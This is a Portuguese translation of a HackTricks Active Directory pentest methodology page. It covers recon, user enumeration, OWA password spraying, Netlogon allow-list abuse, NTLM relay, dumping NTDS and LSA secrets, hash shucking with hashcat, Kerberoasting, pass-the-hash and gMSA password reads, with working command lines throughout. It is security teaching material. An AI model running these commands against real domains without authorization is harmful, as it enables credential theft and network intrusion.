# <span class="translation-source-anchor" id="active-directory-methodology"></span>Metodologia do Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Visão geral básica

O **Active Directory** é uma tecnologia fundamental que permite aos **administradores de rede** criar e gerenciar com eficiência **domínios**, **usuários** e **objetos** em uma rede. Ele foi projetado para ser escalável, facilitando a organização de um grande número de usuários em **grupos** e **subgrupos** gerenciáveis, ao mesmo tempo que controla os **direitos de acesso** em vários níveis.

A estrutura do **Active Directory** é composta por três camadas principais: **domínios**, **árvores** e **florestas**. Um **domínio** abrange uma coleção de objetos, como **usuários** ou **dispositivos**, que compartilham um banco de dados comum. **Árvores** são grupos desses domínios vinculados por uma estrutura compartilhada, e uma **floresta** representa a coleção de várias árvores, interconectadas por meio de **relações de confiança**, formando a camada mais alta da estrutura organizacional. **Direitos de acesso** e de **comunicação** específicos podem ser designados em cada um desses níveis.

Os principais conceitos do **Active Directory** incluem:

1. **Diretório** – Armazena todas as informações relacionadas aos objetos do Active Directory.
2. **Objeto** – Designa entidades dentro do diretório, incluindo **usuários**, **grupos** ou **pastas compartilhadas**.
3. **Domínio** – Serve como contêiner para objetos do diretório, permitindo que vários domínios coexistam em uma **floresta**, cada um mantendo sua própria coleção de objetos.
4. **Árvore** – Um agrupamento de domínios que compartilham um domínio raiz comum.
5. **Floresta** – O nível mais alto da estrutura organizacional do Active Directory, composto por várias árvores com **relações de confiança** entre elas.

**Active Directory Domain Services (AD DS)** abrange uma série de serviços essenciais para o gerenciamento centralizado e a comunicação em uma rede. Esses serviços incluem:

1. **Serviços de Domínio** – Centralizam o armazenamento de dados e gerenciam as interações entre **usuários** e **domínios**, incluindo funcionalidades de **autenticação** e **pesquisa** .
2. **Serviços de Certificados** – Supervisionam a criação, distribuição e gestão de **certificados digitais** seguros.
3. **Serviços de Diretório Leve** – Oferecem suporte a aplicativos habilitados para diretório por meio do **protocolo LDAP**.
4. **Serviços de Federação de Diretórios** – Oferecem recursos de **autenticação única** para autenticar usuários em vários aplicativos Web em uma única sessão.
5. **Gerenciamento de Direitos** – Ajuda a proteger materiais protegidos por direitos autorais, regulando sua distribuição e uso não autorizados.
6. **Serviço DNS** – Essencial para a resolução de **nomes de domínio**.

Para uma explicação mais detalhada, consulte: [**TechTerms - Definição de Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Autenticação Kerberos**

Para aprender a **atacar um AD** , você precisa **entender** muito bem o **processo de autenticação Kerberos**.\
[**Leia esta página se ainda não sabe como funciona.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Guia de referência rápida

Você pode levar muitas coisas para [https://wadcoms.github.io/](https://wadcoms.github.io) para ter uma visão rápida dos comandos que pode executar para enumerar/explorar um AD.

> [!WARNING]
> A comunicação Kerberos normalmente **exige um nome de domínio totalmente qualificado (FQDN)** para que o cliente possa obter um tíquete para o SPN correto. O acesso a uma máquina por endereço IP geralmente recorre ao NTLM em vez do Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Reconhecimento do Active Directory (sem credenciais/sessões)

Se você tiver apenas acesso a um ambiente AD, mas não tiver credenciais/sessões, poderá:

- **Testar a segurança da rede:**
  - Verifique a rede, encontre máquinas e portas abertas e tente **explorar vulnerabilidades** ou **extrair credenciais** delas (por exemplo, [impressoras podem ser alvos muito interessantes](ad-information-in-printers.md)).
  - A enumeração de DNS pode fornecer informações sobre servidores importantes no domínio, como servidores Web, impressoras, compartilhamentos, VPN, mídia etc.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Consulte a [**Metodologia geral de pentest**](../../generic-methodologies-and-resources/pentesting-methodology.md) para saber mais sobre como fazer isso.
- **Verifique o acesso nulo e de convidado aos serviços SMB** (isso não funciona nas versões modernas do Windows):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Você encontra aqui um guia mais detalhado sobre como enumerar um servidor SMB:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Enumerar o LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Você encontra aqui um guia mais detalhado sobre como enumerar o LDAP (preste **atenção especial ao acesso anônimo**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Envenenar a rede**
  - Obter credenciais [**personificando serviços com o Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Acessar o host [**abusando do ataque de retransmissão**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Obter credenciais **expondo** [**serviços UPnP falsos com o evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Extraia nomes de usuário/nomes de documentos internos, redes sociais e serviços (principalmente sites) nos ambientes do domínio, além de fontes disponíveis publicamente.
  - Se encontrar os nomes completos dos funcionários da empresa, você pode tentar diferentes **padrões de nome de usuário do AD (**[**leia isto**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Os padrões mais comuns são: _NomeSobrenome_, _Nome.Sobrenome_, _NomSob_ (3 letras de cada), _Nom.Sob_, _NSobrenome_, _N.Sobrenome_, _SobrenomeNome_, _Sobrenome.Nome_, _SobrenomeN_, _Sobrenome.N_, 3 _letras aleatórias e 3 números aleatórios_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Enumeração de usuários

- **Enumeração anônima de SMB/LDAP:** Consulte as páginas sobre [**pentest de SMB**](../../network-services-pentesting/pentesting-smb/index.html) e [**pentest de LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Enumeração com Kerbrute**: Quando um **nome de usuário inválido é solicitado** , o servidor responde com o código de **erro do Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, permitindo determinar que o nome de usuário é inválido. **Nomes de usuário válidos** retornarão uma resposta **TGT em um AS-REP** ou o erro _KRB5KDC_ERR_PREAUTH_REQUIRED_, indicando que o usuário precisa realizar a pré-autenticação.
- **Sem autenticação no MS-NRPC**: Uso do nível de autenticação = 1 (sem autenticação) na interface MS-NRPC (Netlogon) dos controladores de domínio. O método chama a função `DsrGetDcNameEx2` após se vincular à interface MS-NRPC para verificar se o usuário ou computador existe, sem nenhuma credencial. A ferramenta [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) implementa esse tipo de enumeração. A pesquisa pode ser encontrada [aqui](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Servidor OWA (Outlook Web Access)**

Se você encontrou um desses servidores na rede, também pode fazer **enumeração de usuários nele**. Por exemplo, você poderia usar a ferramenta [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Você pode encontrar listas de nomes de usuário [**neste repositório do GitHub**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) e neste outro ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> No entanto, você deve ter **os nomes das pessoas que trabalham na empresa** a partir da etapa de reconhecimento que deveria ter realizado antes disso. Com o nome e o sobrenome, você poderia usar o script [**namemash.py**](https://gist.github.com/superkojiman/11076951) para gerar possíveis nomes de usuário válidos.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Abuso da lista de permissões do canal vulnerável do Netlogon (Onelogon)

Mesmo depois que o **Zerologon** é corrigido no DC, contas explicitamente incluídas na lista de permissões ainda podem estar expostas ao **comportamento legado/vulnerável do canal seguro do Netlogon**. A configuração arriscada é a GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** ou o valor de registro correspondente **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Esse valor é um **descritor de segurança SDDL** (consulte [Descritores de segurança](security-descriptors.md)). Qualquer conta ou grupo com a ACE relevante na DACL pode ser alvo. Por exemplo, `O:BAG:BAD:(A;;RC;;;WD)` efetivamente inclui **Todos** na lista de permissões.

Fluxo de trabalho prático para operadores:

1. **Identifique as entidades principais incluídas na lista de permissões** verificando tanto o **SYSVOL/GPO** quanto o **registro ativo do DC**.
2. **Resolva os SIDs** encontrados no SDDL para identificar usuários/computadores reais do AD e priorize **contas de máquina de DC**, **contas de confiança** e outras máquinas privilegiadas.
3. Tente repetidamente a **autenticação MS-NRPC / Netlogon** usando a conta incluída na lista de permissões.
4. Após uma tentativa bem-sucedida, abuse da **definição de senha do Netlogon** para redefinir a senha da conta-alvo (o PoC público a define como uma string vazia).<sup>[[9]](#references)[[10]](#references)</sup>

Exemplos rápidos de triagem/laboratório do artefato público:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- O **scanner** é útil porque a lista de permissões efetiva pode estar no **SYSVOL**, no **registro** ou em ambos.
- O próprio caminho de exploração é importante porque **não exige privilégios de Administrador do Domínio** depois que uma conta vulnerável é identificada.
- Comprometer uma **conta de máquina de Controlador de Domínio** , como `DC$`, é especialmente perigoso, pois redefinir essa senha pode viabilizar diretamente caminhos mais amplos de **comprometimento do AD** .
- A **viabilidade da força bruta** depende do modo: o artefato público descreve uma abordagem meet-in-the-middle, uma força bruta de **24 bits** quando outra conta de computador está disponível e variantes mais lentas de **32 bits** .

Observações sobre detecção e proteção:

- Audite a política de lista de permissões e remova tudo, exceto as exceções temporárias de compatibilidade explicitamente necessárias.
- Monitore os eventos **System** dos DCs **5827/5828/5829/5830/5831** para detectar conexões Netlogon vulneráveis que estejam sendo negadas, identificadas ou explicitamente permitidas pela política.
- Trate as contas em `VulnerableChannelAllowList` como de **alto risco** até que a dependência legada seja removida.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Saber um ou vários nomes de usuário

Certo, então você já sabe que tem um nome de usuário válido, mas nenhuma senha... Então tente:

- [**ASREPRoast**](asreproast.md): Se um usuário **não tiver** o atributo _DONT_REQ_PREAUTH_ , você poderá **solicitar uma mensagem AS_REP** para esse usuário, que conterá alguns dados criptografados por uma derivação da senha do usuário.
- [ **pulverização de senhas**](password-spraying.md): Vamos tentar as **senhas mais comuns** com cada um dos usuários descobertos; talvez algum usuário esteja usando uma senha fraca (tenha em mente a política de senhas!).
  - Observe que você também pode **fazer password spraying em servidores OWA** para tentar obter acesso aos servidores de e-mail dos usuários.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Envenenamento de LLMNR/NBT-NS

Talvez você consiga **obter** alguns **hashes** de desafio para quebrar ao **envenenar** alguns protocolos da **rede**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relay NTLM

A enumeração do Active Directory fornece nomes de usuário, identificadores de e-mail e padrões de nomenclatura, hosts candidatos e serviços que podem ser induzidos a autenticar. Use esse contexto para identificar [**ataques de retransmissão**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM viáveis e possíveis caminhos para entrar no ambiente do AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Reconhecimento baseado em workspace do NetExec e verificações da postura de retransmissão

- Use os workspaces **`nxcdb`** para manter o estado do reconhecimento do AD por operação: `workspace create <name>` gera bancos de dados SQLite por protocolo em `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap etc.). Alterne as visualizações com `proto smb|mssql|winrm` e liste os segredos coletados com `creds`. Apague manualmente os dados confidenciais ao terminar: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- A descoberta rápida de sub-redes com **`netexec smb <cidr>`** revela o **domínio**, a **compilação do sistema operacional**, os **requisitos de assinatura SMB** e a **autenticação nula**. Os membros que exibem `(signing:False)` são **vulneráveis à retransmissão**, enquanto os controladores de domínio geralmente exigem assinatura.
- Gere **nomes de host em /etc/hosts** diretamente da saída do NetExec para facilitar o direcionamento:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Quando a **retransmissão SMB para o DC é bloqueada** pela assinatura, ainda verifique a postura do **LDAP** : `netexec ldap <dc>` destaca `(signing:None)` / vinculação de canal fraca. Um DC que exige assinatura SMB, mas tem a assinatura LDAP desativada, continua sendo um alvo viável de **retransmissão para LDAP** para abusos como **RBCD sem SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Vazamentos de credenciais de impressoras no lado do cliente → validação em massa de credenciais de domínio

- As interfaces web de impressoras às vezes **incorporam senhas de administrador mascaradas no HTML**. A visualização do código-fonte/ferramentas de desenvolvimento pode revelar o texto simples (por exemplo, `<input value="<password>">`), permitindo acesso com autenticação básica a repositórios de digitalização/impressão.
- Os trabalhos de impressão recuperados podem conter **documentos de integração em texto simples** com senhas por usuário. Mantenha os pares alinhados durante os testes:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Roubar credenciais NTLM

Se você consegue **acessar outros PCs ou compartilhamentos** com o **usuário nulo ou convidado** , pode **colocar arquivos** (como um arquivo SCF) que, se forem acessados de alguma forma, t**riggerarão uma autenticação NTLM contra você** , assim você pode **roubar** o **desafio NTLM** para quebrá-lo:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Ataques de Hash Shucking e NT-Candidate

O **hash shucking** trata cada hash NT que você já possui como uma senha candidata para outros formatos mais lentos, cujo material de chave é derivado diretamente do hash NT. Em vez de forçar senhas longas em tickets Kerberos RC4, desafios NetNTLM ou credenciais em cache, você fornece os hashes NT aos modos NT-candidate do Hashcat e deixa que ele valide a reutilização de senhas sem jamais descobrir o texto simples. Isso é especialmente eficaz após o comprometimento de um domínio, quando é possível coletar milhares de hashes NT atuais e históricos.<sup>[[5]](#references)</sup>

Use shucking quando:

- Você tiver um conjunto de hashes NT obtidos por DCSync, despejos SAM/SECURITY ou cofres de credenciais e precisar testar a reutilização em outros domínios/florestas.
- Você capturar material Kerberos baseado em RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), respostas NetNTLM ou blobs DCC/DCC2.
- Você quiser comprovar rapidamente a reutilização de senhas longas impossíveis de quebrar e fazer imediatamente um pivô via Pass-the-Hash.

A técnica **não funciona** contra tipos de criptografia cujas chaves não são o hash NT (por exemplo, Kerberos etype 17/18 AES). Se um domínio impuser o uso exclusivo de AES, você precisará voltar aos modos de senha normais.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Criando um conjunto de hashes NT

- **DCSync/NTDS** – Use `secretsdump.py` com o histórico para obter o maior conjunto possível de hashes NT (e seus valores anteriores):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  As entradas do histórico ampliam consideravelmente o conjunto de candidatos, pois a Microsoft pode armazenar até 24 hashes anteriores por conta. Para conhecer outras formas de coletar segredos NTDS, consulte:

{{#ref}}
dcsync.md
{{#endref}}

- **Despejos de cache de endpoint** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (ou `lsadump::sam /patch` do Mimikatz) extrai dados locais de SAM/SECURITY e logons de domínio em cache (DCC/DCC2). Remova as duplicatas e acrescente esses hashes à mesma lista `nt_candidates.txt`.
- **Acompanhe os metadados** – Mantenha o nome de usuário/domínio que originou cada hash (mesmo que a lista de palavras contenha apenas valores hexadecimais). Os hashes correspondentes indicam imediatamente qual principal está reutilizando uma senha quando o Hashcat exibe a candidata vencedora.
- Prefira candidatos da mesma floresta ou de uma floresta confiável; isso maximiza a chance de correspondência durante o shucking.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Modos de candidatos NT do Hashcat

| Tipo de hash                                | Modo de senha | Modo de candidato NT |
| ---------------------------------------- | ------------- | ----------------- |
| Credenciais de domínio em cache (DCC)          | 1100          | 31500             |
| Credenciais de domínio em cache 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Pré-autenticação AS-REQ do Kerberos 5 etype 23      | 7500          | _N/A_             |
| TGS-REP do Kerberos 5 etype 23 (Kerberoast) | 13100         | 35300             |
| AS-REP do Kerberos 5 etype 23               | 18200         | 35400             |

Notes:

- As entradas de candidatos NT **devem continuar sendo hashes NT brutos de 32 caracteres hexadecimais**. Desative os mecanismos de regras (sem `-r` nem modos híbridos), pois a modificação corrompe o material de chave do candidato.
- Esses modos não são inerentemente mais rápidos, mas o espaço de chaves do NTLM (~30.000 MH/s em um M3 Max) é ~100× mais rápido que o RC4 do Kerberos (~300 MH/s). Testar uma lista NT selecionada é muito mais barato do que explorar todo o espaço de senhas no formato lento.
- Sempre use a **versão mais recente do Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`), pois os modos 31500/31600/35300/35400 foram lançados recentemente.<sup>[[7]](#references)</sup>
- Atualmente, não há modo NT para pré-autenticação AS-REQ, e os etypes AES (19600/19700) exigem a senha em texto simples, pois suas chaves são derivadas por PBKDF2 a partir de senhas UTF-16LE, e não de hashes NT brutos.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Exemplo – Kerberoast RC4 (modo 35300)

1. Capture um TGS RC4 para um SPN de destino usando um usuário com poucos privilégios (consulte a página do Kerberoast para obter detalhes):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Extraia o ticket usando sua lista NT:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   O Hashcat deriva a chave RC4 de cada candidato NT e valida o blob `$krb5tgs$23$...`. Uma correspondência confirma que a conta de serviço usa um dos seus hashes NT existentes.

3. Faça pivot imediatamente via PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Se necessário, você pode recuperar o texto simples mais tarde com `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Exemplo – Credenciais em cache (modo 31600)

1. Despeje os logons em cache de uma estação de trabalho comprometida:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Copie a linha DCC2 do usuário de domínio de interesse para `dcc2_highpriv.txt` e extraia as credenciais:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Uma correspondência bem-sucedida revela o hash NT já conhecido na sua lista, comprovando que o usuário em cache está reutilizando uma senha. Use-o diretamente para PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) ou faça força bruta no modo NTLM rápido para recuperar a string.

O mesmo fluxo de trabalho se aplica a respostas a desafios NetNTLM (`-m 27000/27100`) e DCC (`-m 31500`). Assim que uma correspondência for identificada, você pode iniciar um ataque de relay, PtH via SMB/WMI/WinRM ou tentar novamente quebrar o hash NT offline usando máscaras/regras.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Enumeração do Active Directory COM credenciais/sessão

Nesta fase, você precisa ter **comprometido as credenciais ou uma sessão de uma conta de domínio válida.** Se tiver credenciais válidas ou um shell como usuário do domínio, **lembre-se de que as opções apresentadas anteriormente continuam disponíveis para comprometer outros usuários**.

Antes de iniciar a enumeração autenticada, entenda o **problema do double-hop do Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Enumeração

Comprometer uma conta é um **grande passo para avaliar o domínio**, pois permite a **enumeração autenticada do Active Directory**:

Quanto ao [**ASREPRoast**](asreproast.md), agora você pode encontrar todos os usuários potencialmente vulneráveis, e, quanto ao [**Password Spraying**](password-spraying.md), você pode obter uma **lista de todos os nomes de usuário** e testar a senha da conta comprometida, senhas vazias e novas senhas promissoras.

- Você pode usar o [**CMD para fazer um reconhecimento básico**](../basic-cmd-for-pentesters.md#domain-info)
- Você também pode usar o [**PowerShell para reconhecimento**](../basic-powershell-for-pentesters/index.html), que será mais discreto
- Você também pode [**usar o powerview**](../basic-powershell-for-pentesters/powerview.md) para extrair informações mais detalhadas
- Outra ferramenta incrível para reconhecimento em um Active Directory é o [**BloodHound**](bloodhound.md). Ela **não é muito discreta** (dependendo dos métodos de coleta usados), mas, **se isso não for uma preocupação** , vale muito a pena experimentá-la. Descubra onde os usuários podem se conectar via RDP, encontre caminhos para outros grupos etc.
  - **Outras ferramentas automatizadas de enumeração do AD são:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**Registros DNS do AD**](ad-dns-records.md), pois podem conter informações interessantes.
- Uma **ferramenta com interface gráfica** que você pode usar para enumerar o diretório é o **AdExplorer.exe** , do pacote **SysInternal** .
- Você também pode pesquisar no banco de dados LDAP com **ldapsearch** para procurar credenciais nos campos _userPassword_ e _unixUserPassword_, ou até mesmo nas notas _description_ e _info_ dos usuários. Um token sem rótulo, com aparência de senha, em _info_ é apenas um candidato: confirme separadamente sua finalidade e validade e evite incluir o conteúdo das notas na saída da enumeração de rotina. Veja [Password in AD User comment on PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) para conhecer outros métodos.
- Revise os scripts **acessíveis** de logon de domínio e mapeamento de unidades em `\\<dc>\NETLOGON` ou `\\<dc>\SYSVOL\<domain>\scripts` quando houver autorização. A [Microsoft documenta](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) a função do compartilhamento NETLOGON como diretório de scripts. Liste primeiro os nomes e, em seguida, inspecione apenas os scripts relevantes, legíveis e dentro do limite de tamanho; não despeje um compartilhamento inteiro nem exiba valores de credenciais durante a enumeração de rotina. Uma chamada do PowerShell a [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **não** protege uma senha literal armazenada no script. A chamada, por si só, não prova que um segredo esteja codificado diretamente: rastreie a entrada real e, em seguida, verifique separadamente a conta, a validade da credencial e os privilégios. Um script de domínio é uma análise remota de compartilhamentos, separada da enumeração do host local.
- Se estiver usando **Linux**, você também pode enumerar o domínio com [**pywerview**](https://github.com/the-useless-one/pywerview).
- Você também pode experimentar ferramentas automatizadas, como:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Extraindo todos os usuários do domínio**

  É muito fácil obter todos os nomes de usuário do domínio no Windows (`net user /domain` ,`Get-DomainUser` ou `wmic useraccount get name,sid`). No Linux, você pode usar: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` ou `enum4linux -a -u "user" -p "password" <DC IP>`

> Embora esta seção de enumeração pareça curta, ela é a parte mais importante de todas. Acesse os links (principalmente os de cmd, PowerShell, PowerView e BloodHound), aprenda a enumerar um domínio e pratique até se sentir à vontade. Durante uma avaliação, este será o momento decisivo para encontrar um caminho até DA ou decidir que nada pode ser feito.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Contas de computador pré-criadas previsíveis -> acesso à senha do gMSA

Contas de computador preparadas para ingressos legados podem manter uma senha inicial previsível. O módulo `pre2k` do NetExec identifica o valor característico de `userAccountControl` `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) e tenta obter um TGT Kerberos usando os primeiros 14 caracteres do nome do computador em letras minúsculas, sem o `$` final. Considere esse valor UAC um seletor de candidatos, em vez de presumir que a participação em **Pre-Windows 2000 Compatible Access** , por si só, prove que a senha é fraca.<sup>[[18]](#references)[[20]](#references)</sup>

Use a enumeração LDAP autenticada para testar os candidatos e salvar os TGTs obtidos com sucesso. `ALL=True` amplia os testes para além dos objetos que correspondem ao filtro padrão `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Uma falha na conexão padrão/NTLM **não** invalida essa constatação: teste com `-k`, um FQDN que seja resolvido para o DC e um relógio sincronizado com o KDC. As execuções bem-sucedidas do módulo gravam listas de candidatos e ccaches obtidos em `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Após comprometer a entidade de computador, mapeie suas associações a grupos aninhados e seus direitos de saída. Em particular, as entidades listadas no descritor de segurança `msDS-GroupMSAMembership` de um gMSA podem ler `msDS-ManagedPassword`; A saída `--gmsa` do NetExec mostra as entidades autorizadas e retorna o hash NT atual quando o computador autenticado tem autorização.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Em seguida, avalie o gMSA recuperado como qualquer outra credencial: verifique as associações a grupos locais e do domínio, os direitos de logon, os SPNs, a delegação e os serviços acessíveis antes de tentar pass-the-hash. Este método de recuperação baseado em ACL é diferente de [Golden gMSA/dMSA](golden-dmsa-gmsa.md), que deriva senhas gerenciadas após o comprometimento da chave raiz KDS.<sup>[[20]](#references)</sup>

Uma entidade de computador também pode ter controle de saída sobre outros objetos de computador ou grupos. Depois de obter uma, examine separadamente suas associações aninhadas e ACLs efetivas: um direito de gravação em outro objeto de computador pode permitir a alteração de uma conta, e os direitos de associação a grupos podem levar a uma função de logon. Um sinalizador de conta preparada, uma convenção de nomenclatura previsível ou uma relação `GenericWrite`, por si só, não comprova o caminho completo.

Uma cópia legível de um blob `msDS-ManagedPassword` em um arquivo, compartilhamento ou backup representa um caminho de exposição separado: a ACL de leitura do LDAP não protege uma cópia armazenada em outro lugar. Valide se os dados são um blob de senha gerenciada antes de interpretá-los e diferencie isso tanto de uma leitura LDAP autorizada quanto da derivação de uma chave raiz do KDS.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Kerberoasting consiste em obter **tickets TGS** usados por serviços vinculados a contas de usuário e quebrar sua criptografia — baseada em senhas de usuário — **offline**.

Saiba mais sobre isso em:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Conexão remota (RDP, SSH, FTP, Win-RM etc.)

